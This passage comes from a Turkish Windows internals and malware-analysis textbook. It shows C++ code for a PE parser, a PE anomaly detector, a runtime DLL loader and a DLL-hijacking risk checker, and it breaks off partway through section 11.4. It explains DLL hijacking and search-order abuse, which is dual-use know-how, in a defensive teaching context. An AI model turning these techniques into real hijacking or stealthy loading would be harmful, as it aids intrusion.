    if (fileData.empty()) return 1;
    
    uint8_t* base = fileData.data();
    
    std::cout << "\n=====================================\n";
    std::cout << "  PE PARSER — " << argv[1] << "\n";
    std::cout << "  Dosya Boyutu: " << fileData.size() << " byte\n";
    std::cout << "=====================================\n";

    // ── 2. DOS Header ──
    auto* dosHeader = reinterpret_cast<IMAGE_DOS_HEADER*>(base);
    
    if (dosHeader->e_magic != IMAGE_DOS_SIGNATURE) { // 0x5A4D = "MZ"
        std::cerr << "HATA: Gecersiz DOS imzasi! " 
                  << "(beklenen: 0x5A4D, bulunan: 0x" 
                  << std::hex << dosHeader->e_magic << ")" << std::endl;
        return 1;
    }
    
    std::cout << "\n--- DOS HEADER ---\n";
    std::cout << "e_magic  : 0x" << std::hex << dosHeader->e_magic 
              << " (MZ)" << std::endl;
    std::cout << "e_lfanew : 0x" << std::hex << dosHeader->e_lfanew 
              << " (PE Header offset)" << std::endl;

    // ── 3. NT Headers ──
    auto* ntHeaders = reinterpret_cast<IMAGE_NT_HEADERS64*>(
        base + dosHeader->e_lfanew
    );
    
    if (ntHeaders->Signature != IMAGE_NT_SIGNATURE) { // 0x00004550 = "PE\0\0"
        std::cerr << "HATA: Gecersiz PE imzasi!" << std::endl;
        return 1;
    }
    
    // ── 4. File Header ──
    auto& fileHeader = ntHeaders->FileHeader;
    
    std::cout << "\n--- FILE HEADER ---\n";
    std::cout << "Machine          : 0x" << std::hex << fileHeader.Machine;
    if (fileHeader.Machine == IMAGE_FILE_MACHINE_AMD64) 
        std::cout << " (x64)";
    else if (fileHeader.Machine == IMAGE_FILE_MACHINE_I386) 
        std::cout << " (x86)";
    else if (fileHeader.Machine == 0xAA64) 
        std::cout << " (ARM64)";
    std::cout << std::endl;
    
    std::cout << "Section Sayisi   : " << std::dec 
              << fileHeader.NumberOfSections << std::endl;
    
    // TimeDateStamp → okunabilir tarih
    std::time_t timestamp = fileHeader.TimeDateStamp;
    char timeBuf[64];
    std::strftime(timeBuf, sizeof(timeBuf), "%Y-%m-%d %H:%M:%S", 
                  std::gmtime(&timestamp));
    std::cout << "Derleme Zamani   : " << timeBuf << " UTC" << std::endl;
    
    std::cout << "Characteristics  : 0x" << std::hex 
              << fileHeader.Characteristics;
    if (fileHeader.Characteristics & IMAGE_FILE_EXECUTABLE_IMAGE) 
        std::cout << " [EXE]";
    if (fileHeader.Characteristics & IMAGE_FILE_DLL)              
        std::cout << " [DLL]";
    if (fileHeader.Characteristics & IMAGE_FILE_LARGE_ADDRESS_AWARE) 
        std::cout << " [LARGE_ADDR]";
    std::cout << std::endl;

    // ── 5. Optional Header ──
    auto& optHeader = ntHeaders->OptionalHeader;
    
    std::cout << "\n--- OPTIONAL HEADER ---\n";
    std::cout << "Magic            : 0x" << std::hex << optHeader.Magic;
    if (optHeader.Magic == IMAGE_NT_OPTIONAL_HDR64_MAGIC)
        std::cout << " (PE32+ / 64-bit)";
    else if (optHeader.Magic == IMAGE_NT_OPTIONAL_HDR32_MAGIC)
        std::cout << " (PE32 / 32-bit)";
    std::cout << std::endl;
    
    std::cout << "Entry Point (RVA): 0x" << std::hex 
              << optHeader.AddressOfEntryPoint << std::endl;
    std::cout << "ImageBase        : 0x" << std::hex 
              << optHeader.ImageBase << std::endl;
    std::cout << "SectionAlignment : 0x" << std::hex 
              << optHeader.SectionAlignment << std::endl;
    std::cout << "FileAlignment    : 0x" << std::hex 
              << optHeader.FileAlignment << std::endl;
    std::cout << "SizeOfImage      : 0x" << std::hex 
              << optHeader.SizeOfImage 
              << " (" << std::dec << optHeader.SizeOfImage 
              << " byte)" << std::endl;
    
    // Güvenlik bayrakları
    std::cout << "\n--- GUVENLIK BAYRAKLARI ---\n";
    WORD dllch = optHeader.DllCharacteristics;
    std::cout << "ASLR (DYNAMIC_BASE)  : " 
              << ((dllch & IMAGE_DLLCHARACTERISTICS_DYNAMIC_BASE) ? "AKTIF" : "KAPALI") 
              << std::endl;
    std::cout << "DEP/NX (NX_COMPAT)   : " 
              << ((dllch & IMAGE_DLLCHARACTERISTICS_NX_COMPAT) ? "AKTIF" : "KAPALI") 
              << std::endl;
    std::cout << "CFG (GUARD_CF)       : " 
              << ((dllch & IMAGE_DLLCHARACTERISTICS_GUARD_CF) ? "AKTIF" : "KAPALI") 
              << std::endl;
    std::cout << "High Entropy ASLR    : " 
              << ((dllch & IMAGE_DLLCHARACTERISTICS_HIGH_ENTROPY_VA) ? "AKTIF" : "KAPALI") 
              << std::endl;
    std::cout << "No SEH               : " 
              << ((dllch & IMAGE_DLLCHARACTERISTICS_NO_SEH) ? "EVET" : "HAYIR") 
              << std::endl;

    // ── 6. Section Table ──
    auto* sections = IMAGE_FIRST_SECTION(ntHeaders);
    WORD numSections = fileHeader.NumberOfSections;
    
    std::cout << "\n--- SECTION TABLE ---\n";
    std::cout << std::left 
              << std::setw(10) << "Isim"
              << std::setw(12) << "VirtAddr"
              << std::setw(12) << "VirtSize"
              << std::setw(12) << "RawOffset"
              << std::setw(12) << "RawSize"
              << "Izinler" << std::endl;
    std::cout << std::string(70, '-') << std::endl;
    
    for (WORD i = 0; i < numSections; i++) {
        // Section adı 8 byte, null-terminated olmayabilir
        char name[9] = {};
        std::memcpy(name, sections[i].Name, 8);
        
        std::cout << std::left 
                  << std::setw(10) << name
                  << "0x" << std::hex << std::setw(10) 
                  << sections[i].VirtualAddress
                  << "0x" << std::setw(10) 
                  << sections[i].Misc.VirtualSize
                  << "0x" << std::setw(10) 
                  << sections[i].PointerToRawData
                  << "0x" << std::setw(10) 
                  << sections[i].SizeOfRawData
                  << CharacteristicsToString(sections[i].Characteristics)
                  << std::endl;
        
        // Güvenlik uyarısı: RWX section tespiti
        DWORD ch = sections[i].Characteristics;
        if ((ch & IMAGE_SCN_MEM_EXECUTE) && (ch & IMAGE_SCN_MEM_WRITE)) {
            std::cout << "  ⚠ UYARI: Bu section hem yazilabilir hem "
                      << "calistirilabilir (RWX)! Supe olabilir." << std::endl;
        }
    }

    // ── 7. Import Table ──
    auto& importDir = optHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];
    
    if (importDir.VirtualAddress != 0) {
        DWORD importOffset = RvaToFileOffset(importDir.VirtualAddress, 
                                              sections, numSections);
        
        std::cout << "\n--- IMPORT TABLE ---\n";
        
        auto* importDesc = reinterpret_cast<IMAGE_IMPORT_DESCRIPTOR*>(
            base + importOffset
        );
        
        // Son giriş tamamen sıfırdır (null terminator)
        while (importDesc->Name != 0) {
            DWORD nameOffset = RvaToFileOffset(importDesc->Name, 
                                                sections, numSections);
            const char* dllName = reinterpret_cast<const char*>(
                base + nameOffset
            );
            
            std::cout << "\n  DLL: " << dllName << std::endl;
            
            // ILT'den fonksiyon isimlerini oku
            DWORD iltRva = importDesc->OriginalFirstThunk;
            if (iltRva == 0) iltRva = importDesc->FirstThunk;
            
            DWORD iltOffset = RvaToFileOffset(iltRva, sections, numSections);
            auto* thunk = reinterpret_cast<IMAGE_THUNK_DATA64*>(
                base + iltOffset
            );
            
            int funcCount = 0;
            while (thunk->u1.AddressOfData != 0) {
                if (thunk->u1.Ordinal & IMAGE_ORDINAL_FLAG64) {
                    // Import by ordinal
                    std::cout << "    [ORD] #" << std::dec 
                              << IMAGE_ORDINAL64(thunk->u1.Ordinal) 
                              << std::endl;
                } else {
                    // Import by name
                    DWORD hintOffset = RvaToFileOffset(
                        static_cast<DWORD>(thunk->u1.AddressOfData),
                        sections, numSections
                    );
                    auto* hintName = reinterpret_cast<IMAGE_IMPORT_BY_NAME*>(
                        base + hintOffset
                    );
                    std::cout << "    [" << std::dec << std::setw(4) 
                              << hintName->Hint << "] " 
                              << hintName->Name << std::endl;
                }
                thunk++;
                funcCount++;
                
                // Çok fazla çıktı olmasın diye ilk 10'u göster
                if (funcCount >= 10) {
                    std::cout << "    ... (ve daha fazlasi)" << std::endl;
                    break;
                }
            }
            
            importDesc++;
        }
    }

    // ── 8. Export Table (DLL ise) ──
    auto& exportDir = optHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    
    if (exportDir.VirtualAddress != 0 && exportDir.Size > 0) {
        DWORD exportOffset = RvaToFileOffset(exportDir.VirtualAddress, 
                                              sections, numSections);
        auto* exportDirectory = reinterpret_cast<IMAGE_EXPORT_DIRECTORY*>(
            base + exportOffset
        );
        
        DWORD nameOffset = RvaToFileOffset(exportDirectory->Name, 
                                            sections, numSections);
        
        std::cout << "\n--- EXPORT TABLE ---\n";
        std::cout << "  DLL Adi        : " 
                  << reinterpret_cast<const char*>(base + nameOffset) 
                  << std::endl;
        std::cout << "  Fonksiyon Sayisi: " << std::dec 
                  << exportDirectory->NumberOfFunctions << std::endl;
        std::cout << "  Isimli Export   : " 
                  << exportDirectory->NumberOfNames << std::endl;
        
        // İlk 15 export'u listele
        DWORD namesOffset = RvaToFileOffset(exportDirectory->AddressOfNames, 
                                             sections, numSections);
        auto* nameRvas = reinterpret_cast<DWORD*>(base + namesOffset);
        
        DWORD limit = min(exportDirectory->NumberOfNames, 15u);
        for (DWORD i = 0; i < limit; i++) {
            DWORD fnNameOff = RvaToFileOffset(nameRvas[i], 
                                               sections, numSections);
            std::cout << "    [" << std::setw(4) << i << "] " 
                      << reinterpret_cast<const char*>(base + fnNameOff) 
                      << std::endl;
        }
        if (exportDirectory->NumberOfNames > 15)
            std::cout << "    ... (ve " 
                      << (exportDirectory->NumberOfNames - 15) 
                      << " tane daha)" << std::endl;
    }

    std::cout << "\n===== Parse tamamlandi. =====\n" << std::endl;
    return 0;
}
```

**Beklenen çıktı** (notepad.exe için):
```
=====================================
  PE PARSER — C:\Windows\System32\notepad.exe
  Dosya Boyutu: 201216 byte
=====================================

--- DOS HEADER ---
e_magic  : 0x5a4d (MZ)
e_lfanew : 0xf8 (PE Header offset)

--- FILE HEADER ---
Machine          : 0x8664 (x64)
Section Sayisi   : 7
Derleme Zamani   : 2025-09-14 08:32:10 UTC
Characteristics  : 0x22 [EXE] [LARGE_ADDR]

--- OPTIONAL HEADER ---
Magic            : 0x20b (PE32+ / 64-bit)
Entry Point (RVA): 0x1a410
ImageBase        : 0x140000000
SectionAlignment : 0x1000
FileAlignment    : 0x200
SizeOfImage      : 0x38000 (229376 byte)

--- GUVENLIK BAYRAKLARI ---
ASLR (DYNAMIC_BASE)  : AKTIF
DEP/NX (NX_COMPAT)   : AKTIF
CFG (GUARD_CF)       : AKTIF
High Entropy ASLR    : AKTIF
No SEH               : HAYIR

--- SECTION TABLE ---
Isim      VirtAddr    VirtSize    RawOffset   RawSize     Izinler
----------------------------------------------------------------------
.text     0x1000      0x1e8a4     0x400       0x1ea00     RX [CODE]
.rdata    0x20000     0xc4b8      0x1ee00     0xc600      R [IDATA]
.data     0x2d000     0x1238      0x2b400     0x800       RW [IDATA]
...
```

---

## 10.11 — Malware'da PE Anomalileri

### 🔬 Teknik Derinlik

PE parser yazarken anomali tespiti eklemek, malware analizinin ilk adımıdır:

| Anomali | Normal Durum | Şüpheli Durum | Neden Şüpheli |
|---------|-------------|---------------|----------------|
| Section adı | `.text`, `.data`, `.rdata` | `.yax0`, `UPX0`, rastgele isim | Packer/crypter kullanılmış |
| Section izinleri | `.text` = RX, `.data` = RW | Herhangi bir section RWX | Self-modifying code, runtime decryption |
| Entry point konumu | `.text` section'ında | Son section'da veya section dışında | Packer'ın ana koda atlama noktası |
| Import sayısı | Onlarca-yüzlerce import | 0-3 import (sadece LoadLibrary, GetProcAddress) | Runtime import resolution (anti-analysis) |
| Section boyutu | VirtualSize ≈ SizeOfRawData | SizeOfRawData >> VirtualSize veya SizeOfRawData = 0 | Packed/compressed data |
| TimeDateStamp | Makul bir tarih | Çok eski (1970) veya gelecek tarihi | Kasıtlı gizleme |
| Checksum | Doğru | Yanlış veya 0 (EXE'lerde) | Modifiye edilmiş binary |

```cpp
// Anomali tespit fonksiyonu (pe_parser.cpp'ye eklenebilir):
void DetectAnomalies(IMAGE_NT_HEADERS64* nt, 
                      IMAGE_SECTION_HEADER* sections,
                      WORD numSections) {
    std::cout << "\n--- ANOMALI TARAMASI ---\n";
    int anomalyCount = 0;
    
    // 1. Entry point section kontrolü
    DWORD ep = nt->OptionalHeader.AddressOfEntryPoint;
    bool epInText = false;
    for (WORD i = 0; i < numSections; i++) {
        char name[9] = {};
        std::memcpy(name, sections[i].Name, 8);
        DWORD start = sections[i].VirtualAddress;
        DWORD end = start + sections[i].Misc.VirtualSize;
        
        if (ep >= start && ep < end) {
            if (std::string(name) != ".text" && i == numSections - 1) {
                std::cout << "  [!] Entry point son section'da (" 
                          << name << ") — packer olabilir\n";
                anomalyCount++;
            }
            epInText = true;
            break;
        }
    }
    if (!epInText) {
        std::cout << "  [!] Entry point hicbir section'da degil!\n";
        anomalyCount++;
    }
    
    // 2. RWX section kontrolü
    for (WORD i = 0; i < numSections; i++) {
        DWORD ch = sections[i].Characteristics;
        if ((ch & IMAGE_SCN_MEM_EXECUTE) && (ch & IMAGE_SCN_MEM_WRITE)) {
            char name[9] = {};
            std::memcpy(name, sections[i].Name, 8);
            std::cout << "  [!] RWX section tespit edildi: " 
                      << name << "\n";
            anomalyCount++;
        }
    }
    
    // 3. Çok az import kontrolü
    auto& importDir = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];
    if (importDir.Size == 0 || importDir.VirtualAddress == 0) {
        std::cout << "  [!] Import tablosu yok — runtime resolution kullaniliyor\n";
        anomalyCount++;
    }
    
    if (anomalyCount == 0)
        std::cout << "  [OK] Bilinen anomali tespit edilmedi.\n";
    else
        std::cout << "  Toplam " << anomalyCount << " anomali bulundu.\n";
}
```

---

## 10.12 — Bölüm Özeti

| Kavram | Açıklama | Konum |
|--------|----------|-------|
| **DOS Header** | MZ imzası + e_lfanew | Offset 0x00, 64 byte |
| **PE Signature** | "PE\0\0" doğrulaması | e_lfanew offset'inde |
| **File Header** | Machine, section sayısı, özellikler | PE imzasından sonra, 20 byte |
| **Optional Header** | Entry point, ImageBase, güvenlik bayrakları, DataDirectory | File Header'dan sonra, 240 byte (x64) |
| **Section Table** | .text/.data/.rdata... VirtualAddress, PointerToRawData, izinler | Optional Header'dan sonra, section başına 40 byte |
| **Import Table** | DLL adları + fonksiyon isimleri/ordinal'leri | DataDirectory[1] |
| **Export Table** | DLL'in sunduğu fonksiyonlar | DataDirectory[0] |
| **Base Relocation** | ASLR desteği, mutlak adres düzeltme tablosu | DataDirectory[5] |
| **IAT** | Çalışma zamanında gerçek fonksiyon adresleriyle doldurulan tablo | DataDirectory[12] |
| **RVA** | Relative Virtual Address — ImageBase'e göre offset | Tüm PE yapılarında kullanılır |

---

## 📝 Bölüm Sonu Ödevi

### Ödev 1: "PE Comparator" (Temel)
İki PE dosyasını karşılaştıran araç yaz:
- Section sayısı, isimleri, boyutları ve izinleri yan yana göster
- Entry point RVA'larını karşılaştır
- Import edilen DLL listelerinin farkını göster (A'da olup B'de olmayan)
- **İpucu:** Bölüm 10'daki `pe_parser.cpp` kodunu temel al, `ParsePE(path)` fonksiyonu iki kez çağır

### Ödev 2: "PE Builder" (Orta)
Sıfırdan minimum çalışan bir PE dosyası oluşturan araç yaz:
- DOS Header + PE Signature + File Header + Optional Header + `.text` section
- `.text` section'a yalnızca `xor eax, eax; ret` (2 byte: `31 C0 C3`) yaz
- Oluşan dosyayı çalıştır → hatasız kapanmalı (exit code 0)
- **İpucu:** `IMAGE_DOS_HEADER`, `IMAGE_NT_HEADERS64`, `IMAGE_SECTION_HEADER` struct'larını `fwrite` ile dosyaya yaz

### Ödev 3: "Malware PE Heuristics" (İleri)
`pe_anomaly_checker.cpp` kodunu genişleterek tam bir heuristik tarayıcı yaz:
- Entropy hesaplama: her section'ın Shannon entropy'si (>7.0 → packed/encrypted)
- Import hash (imphash) hesapla: tüm import'ların MD5'i (malware ailesini tanımlar)
- Rich header analizi: PE'nin derlendiği araç zinciri bilgisini çıkar
- Checksum doğrulama: `OptionalHeader.CheckSum` vs hesaplanan checksum
- Sonuç: 0-10 arası şüphe skoru, her kriter açıklamalı

---

*Sonraki Bölüm: **Bölüm 11 — IAT/EAT & Dynamic Linking: DLL Yükleme Mekanizması, LoadLibrary'nin İç Yüzü ve Manual Mapping Kavramı***



# BÖLÜM 11: IAT/EAT & Dynamic Linking — DLL Yükleme, LoadLibrary'nin İç Yüzü ve Manual Mapping

**Yazar:** Berkehan Arda ÖZDEMİR (2250356014)

---

> *"Bir programın import tablosu, onun kimlik kartıdır. Hangi DLL'lerden hangi fonksiyonları çağırdığını bilirsen, o programın ne yaptığını bilirsin."*

---

## 11.0 — Bu Bölümde Ne Öğreneceksin?

Bölüm 10'da PE formatının iskeletini öğrendin. Şimdi o iskeleti **canlandırıyoruz**: Windows bir DLL'i nasıl yükler, IAT nasıl doldurulur, GetProcAddress gerçekte ne yapar, ve en önemlisi — bu mekanizmaları C++ koduyla nasıl manipüle edersin.

Bu bölüm **ağırlıklı olarak kod** içerir. Teoriyi kompakt tutacağız, asıl gövde çalışan projeler olacak.

---

## 11.1 — DLL Nedir ve Neden Var?

### 🏘️ Köylü Mantığı

Bir mahallede 100 ev var ve hepsinin suya ihtiyacı var. İki seçenek:
- **Statik link:** Her evin kendi kuyusu var. 100 kuyu kazılır, bakımı ayrı, su kalitesi farklı.
- **Dinamik link (DLL):** Mahalleye tek bir su şebekesi çekilir. Herkes aynı kaynağı paylaşır, güncelleme merkezi yapılır.

DLL = Dynamic Link Library = paylaşımlı su şebekesi. `kernel32.dll` bellekte tek kopya durur, 200 process aynı anda onu kullanır.

### 🔬 Kompakt Teknik Özet

- DLL, PE formatında bir dosyadır (Characteristics'te `IMAGE_FILE_DLL` bayrak set)
- Her DLL'in bir `DllMain` giriş noktası olabilir (isteğe bağlı)
- DLL'ler yüklendiğinde process'in adres uzayına **map** edilir
- Aynı DLL farklı process'lerde **farklı adreslere** yüklenebilir (ASLR)
- Physical memory'de tek kopya durur, sayfa tablosu ile paylaşılır

---

## 11.2 — 🏭 Proje: Runtime DLL Yükleme ve Fonksiyon Çağırma

Teoriyi bırakalım, direkt kod yazalım. Aşağıdaki program çalışma zamanında bir DLL yükler ve içinden fonksiyon çağırır:

```cpp
// runtime_dll_loader.cpp
// Derleme: cl /EHsc /W4 /std:c++17 runtime_dll_loader.cpp
//
// Bu program, LoadLibrary + GetProcAddress ile çalışma zamanında
// DLL fonksiyonlarını keşfeder ve çağırır.
// AV/EDR yazılımları tam olarak bu mekanizmayı izler.

#include <Windows.h>
#include <iostream>
#include <string>
#include <functional>

// ─── Yardımcı: Hata mesajını güzelce yazdır ───
void PrintError(const char* context) {
    DWORD err = GetLastError();
    char* msg = nullptr;
    FormatMessageA(
        FORMAT_MESSAGE_ALLOCATE_BUFFER | FORMAT_MESSAGE_FROM_SYSTEM,
        nullptr, err, 0, reinterpret_cast<char*>(&msg), 0, nullptr
    );
    std::cerr << "[HATA] " << context << " — Kod: " << err;
    if (msg) { std::cerr << " — " << msg; LocalFree(msg); }
    std::cerr << std::endl;
}

// ─── DLL'den fonksiyon çağırma wrapper'ı ───
// Template kullanıyoruz çünkü her fonksiyonun imzası farklı.
// FuncType: fonksiyonun typedef'i (ör: int(WINAPI*)(HWND, LPCSTR, LPCSTR, UINT))
template<typename FuncType>
FuncType GetFunction(HMODULE hModule, const char* funcName) {
    auto proc = reinterpret_cast<FuncType>(
        GetProcAddress(hModule, funcName)
    );
    if (!proc) {
        PrintError(funcName);
    }
    return proc;
}

int main() {
    std::cout << "=== Runtime DLL Loader ===" << std::endl;

    // ── 1. user32.dll'i yükle ──
    // LoadLibraryA: DLL'i process'in adres uzayına yükler
    // - DLL zaten yüklüyse referans sayacını artırır, tekrar yüklemez
    // - Başarılıysa HMODULE (DLL'in base adresi) döner
    // - Başarısızsa NULL döner
    HMODULE hUser32 = LoadLibraryA("user32.dll");
    if (!hUser32) {
        PrintError("user32.dll yuklenemedi");
        return 1;
    }
    std::cout << "[+] user32.dll yuklendi. Base: 0x" 
              << std::hex << reinterpret_cast<uintptr_t>(hUser32) << std::endl;

    // ── 2. MessageBoxA fonksiyonunu bul ve çağır ──
    // typedef: int (WINAPI *)(HWND, LPCSTR, LPCSTR, UINT)
    using MessageBoxA_t = int(WINAPI*)(HWND, LPCSTR, LPCSTR, UINT);
    
    auto pMessageBox = GetFunction<MessageBoxA_t>(hUser32, "MessageBoxA");
    if (pMessageBox) {
        std::cout << "[+] MessageBoxA adresi: 0x" 
                  << std::hex << reinterpret_cast<uintptr_t>(pMessageBox) 
                  << std::endl;
        
        // Fonksiyonu çağır — tıpkı normal MessageBoxA gibi çalışır
        pMessageBox(nullptr, "DLL'den dinamik olarak yuklendi!", 
                    "Runtime DLL Loader", MB_OK | MB_ICONINFORMATION);
    }

    // ── 3. ntdll.dll'den undocumented fonksiyon çağır ──
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll"); // Zaten yüklü, LoadLibrary gerekmez
    if (hNtdll) {
        std::cout << "\n[+] ntdll.dll base: 0x" 
                  << std::hex << reinterpret_cast<uintptr_t>(hNtdll) << std::endl;

        // RtlGetVersion: Gerçek Windows sürümünü döndürür
        // (GetVersionEx uyumluluk manifest'ine göre yalan söyleyebilir!)
        typedef NTSTATUS(NTAPI* RtlGetVersion_t)(PRTL_OSVERSIONINFOW);
        
        auto pRtlGetVersion = GetFunction<RtlGetVersion_t>(
            hNtdll, "RtlGetVersion"
        );
        
        if (pRtlGetVersion) {
            RTL_OSVERSIONINFOW osInfo{};
            osInfo.dwOSVersionInfoSize = sizeof(osInfo);
            
            if (pRtlGetVersion(&osInfo) == 0) { // STATUS_SUCCESS
                std::cout << "[+] Gercek Windows surumu: " << std::dec
                          << osInfo.dwMajorVersion << "."
                          << osInfo.dwMinorVersion << "."
                          << osInfo.dwBuildNumber << std::endl;
            }
        }

        // NtQuerySystemInformation ile uptime hesapla
        using NtQSI_t = NTSTATUS(NTAPI*)(ULONG, PVOID, ULONG, PULONG);
        auto pNtQSI = GetFunction<NtQSI_t>(
            hNtdll, "NtQuerySystemInformation"
        );
        
        if (pNtQSI) {
            // SystemTimeOfDayInformation (class = 3)
            struct SYSTEM_TIMEOFDAY_INFO {
                LARGE_INTEGER BootTime;
                LARGE_INTEGER CurrentTime;
                LARGE_INTEGER TimeZoneBias;
                ULONG TimeZoneId;
                ULONG Reserved;
                ULONGLONG BootTimeBias;
                ULONGLONG SleepTimeBias;
            } timeInfo{};
            
            if (pNtQSI(3, &timeInfo, sizeof(timeInfo), nullptr) == 0) {
                // BootTime ve CurrentTime, 100-nanosecond intervals since 1601
                LONGLONG uptimeSeconds = 
                    (timeInfo.CurrentTime.QuadPart - timeInfo.BootTime.QuadPart) 
                    / 10000000LL;
                
                std::cout << "[+] Sistem uptime: " << std::dec
                          << (uptimeSeconds / 3600) << " saat "
                          << ((uptimeSeconds % 3600) / 60) << " dakika "
                          << (uptimeSeconds % 60) << " saniye" << std::endl;
            }
        }
    }

    // ── 4. Yüklenen tüm modülleri listele ──
    std::cout << "\n--- Yuklu Moduller (ilk 10) ---" << std::endl;
    
    // EnumProcessModules ile modül listesi
    // Ama daha basit yol: PEB'deki InMemoryOrderModuleList
    // Bunu Bölüm 12'de detaylı yapacağız. Şimdilik ToolHelp kullanıyoruz:
    
    #include <TlHelp32.h>
    
    HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPMODULE, 
                                            GetCurrentProcessId());
    if (hSnap != INVALID_HANDLE_VALUE) {
        MODULEENTRY32W me{};
        me.dwSize = sizeof(me);
        
        int count = 0;
        if (Module32FirstW(hSnap, &me)) {
            do {
                std::wcout << L"  [" << count << L"] 0x" << std::hex 
                           << reinterpret_cast<uintptr_t>(me.modBaseAddr)
                           << L"  " << me.szModule 
                           << L"  (" << std::dec << me.modBaseSize 
                           << L" byte)" << std::endl;
                count++;
            } while (Module32NextW(hSnap, &me) && count < 10);
        }
        CloseHandle(hSnap);
    }

    // ── 5. Temizlik ──
    FreeLibrary(hUser32);
    std::cout << "\n[+] user32.dll serbest birakildi." << std::endl;
    
    return 0;
}
```

---

## 11.3 — DLL Arama Sırası (DLL Search Order)

### 🔬 Kompakt Teknik Özet

`LoadLibrary("example.dll")` çağrıldığında Windows şu sırayla arar:

```
1. Zaten yüklü mü? (LdrpKnownDllEntry listesi)
   → KnownDLLs: HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs
   → kernel32.dll, ntdll.dll, user32.dll vs. burada listelidir

2. Uygulamanın kendi dizini (EXE'nin bulunduğu klasör)

3. System32 dizini (C:\Windows\System32)

4. Windows dizini (C:\Windows)

5. Mevcut çalışma dizini (Current Working Directory)

6. PATH ortam değişkenindeki dizinler
```

> **🔴 DLL Hijacking Saldırısı:** Eğer bir program tam yol belirtmeden DLL yüklüyorsa (`LoadLibrary("helper.dll")`), saldırgan kendi zararlı `helper.dll`'ini uygulamanın dizinine koyarak çalıştırabilir. Bu saldırı yöntemi hâlâ aktif olarak kullanılmaktadır. **Savunma:** Her zaman tam yol belirtin veya `SetDllDirectory("")` ile mevcut dizini arama listesinden çıkarın.

### 🏭 Proje: DLL Hijacking Kontrol Aracı

```cpp
// dll_hijack_checker.cpp — Bir EXE'nin DLL hijacking'e açık olup olmadığını kontrol et
// Derleme: cl /EHsc /W4 /std:c++17 dll_hijack_checker.cpp
//
// Bu araç, verilen bir EXE'nin import ettiği DLL'lerin
// hangi dizinden yüklendiğini tespit eder.
// Eğer DLL, EXE'nin dizininden yükleniyorsa ve System32'de de
// varsa → potansiyel hijacking riski!

#include <Windows.h>
#include <iostream>
#include <fstream>
#include <vector>
#include <string>
#include <filesystem>

namespace fs = std::filesystem;

// Bölüm 10'daki RvaToFileOffset fonksiyonunun aynısı
DWORD RvaToOffset(DWORD rva, IMAGE_SECTION_HEADER* sec, WORD n) {
    for (WORD i = 0; i < n; i++) {
        if (rva >= sec[i].VirtualAddress && 
            rva < sec[i].VirtualAddress + sec[i].Misc.VirtualSize)
            return sec[i].PointerToRawData + (rva - sec[i].VirtualAddress);
    }
    return 0;
}

// PE'den import edilen DLL isimlerini çıkar
std::vector<std::string> ExtractImportedDLLs(const std::string& path) {
    std::vector<std::string> dlls;
    
    std::ifstream f(path, std::ios::binary | std::ios::ate);
    if (!f) return dlls;
    
    std::vector<uint8_t> buf(static_cast<size_t>(f.tellg()));
    f.seekg(0); 
    f.read(reinterpret_cast<char*>(buf.data()), buf.size());
    
    auto* dos = reinterpret_cast<IMAGE_DOS_HEADER*>(buf.data());
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return dlls;
    
    auto* nt = reinterpret_cast<IMAGE_NT_HEADERS64*>(buf.data() + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return dlls;
    
    auto* sections = IMAGE_FIRST_SECTION(nt);
    auto& impDir = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];
    
    if (impDir.VirtualAddress == 0) return dlls;
    
    DWORD impOff = RvaToOffset(impDir.VirtualAddress, sections, 
                                nt->FileHeader.NumberOfSections);
    auto* desc = reinterpret_cast<IMAGE_IMPORT_DESCRIPTOR*>(buf.data() + impOff);
    
    while (desc->Name != 0) {
        DWORD nameOff = RvaToOffset(desc->Name, sections, 
                                     nt->FileHeader.NumberOfSections);
        if (nameOff > 0 && nameOff < buf.size()) {
            dlls.emplace_back(reinterpret_cast<const char*>(buf.data() + nameOff));
        }
        desc++;
    }
    return dlls;
}

int main(int argc, char* argv[]) {
    if (argc < 2) {
        std::cout << "Kullanim: " << argv[0] << " <exe_yolu>" << std::endl;
        return 1;
    }
    
    std::string exePath = argv[1];
    fs::path exeDir = fs::path(exePath).parent_path();
    
    char sys32[MAX_PATH];
    GetSystemDirectoryA(sys32, MAX_PATH);
    
    std::cout << "\n=== DLL Hijacking Kontrol Araci ===" << std::endl;
    std::cout << "Hedef    : " << exePath << std::endl;
    std::cout << "EXE Dizin: " << exeDir.string() << std::endl;
    std::cout << "System32 : " << sys32 << "\n" << std::endl;

    auto dlls = ExtractImportedDLLs(exePath);
    
    if (dlls.empty()) {
        std::cout << "Import tablosu okunamadi veya bos." << std::endl;
        return 1;
    }
    
    int riskCount = 0;
    
    for (const auto& dll : dlls) {
        fs::path inExeDir = exeDir / dll;
        fs::path inSystem = fs::path(sys32) / dll;
        
        bool existsInExeDir = fs::exists(inExeDir);
        bool existsInSystem = fs::exists(inSystem);
        
        if (existsInExeDir && existsInSystem) {
            // EXE dizininde ve System32'de de var → yüksek risk!
            // Windows önce EXE dizininden yükler (KnownDLLs hariç)
            std::cout << "  [!!] RISKLI  : " << dll 
                      << " — hem EXE dizininde hem System32'de mevcut!" 
                      << std::endl;
            riskCount++;
        } else if (existsInExeDir) {
            std::cout << "  [OK] YEREL   : " << dll 
                      << " — sadece EXE dizininde" << std::endl;
        } else if (existsInSystem) {
            std::cout << "  [OK] SYSTEM  : " << dll 
                      << " — System32'den yukleniyor" << std::endl;
        } else {
            std::cout << "  [??] KAYIP   : " << dll 
                      << " — hicbir yerde bulunamadi!" << std::endl;
        }
    }
    
    std::cout << "\n--- Sonuc ---" << std::endl;
    std::cout << "Toplam DLL    : " << dlls.size() << std::endl;
    std::cout << "Risk tespit   : " << riskCount << std::endl;
    
    if (riskCount > 0) {
        std::cout << "\n[!] DLL hijacking riski tespit edildi!" << std::endl;
        std::cout << "    Oneri: SetDllDirectory(\"\") kullanin veya " 
                  << "tam yol ile LoadLibrary cagirir." << std::endl;
    }
    
    return 0;
}
```

---

## 11.4 — GetProcAddress'in İç Yapısı

### 🏘️ Köylü Mantığı

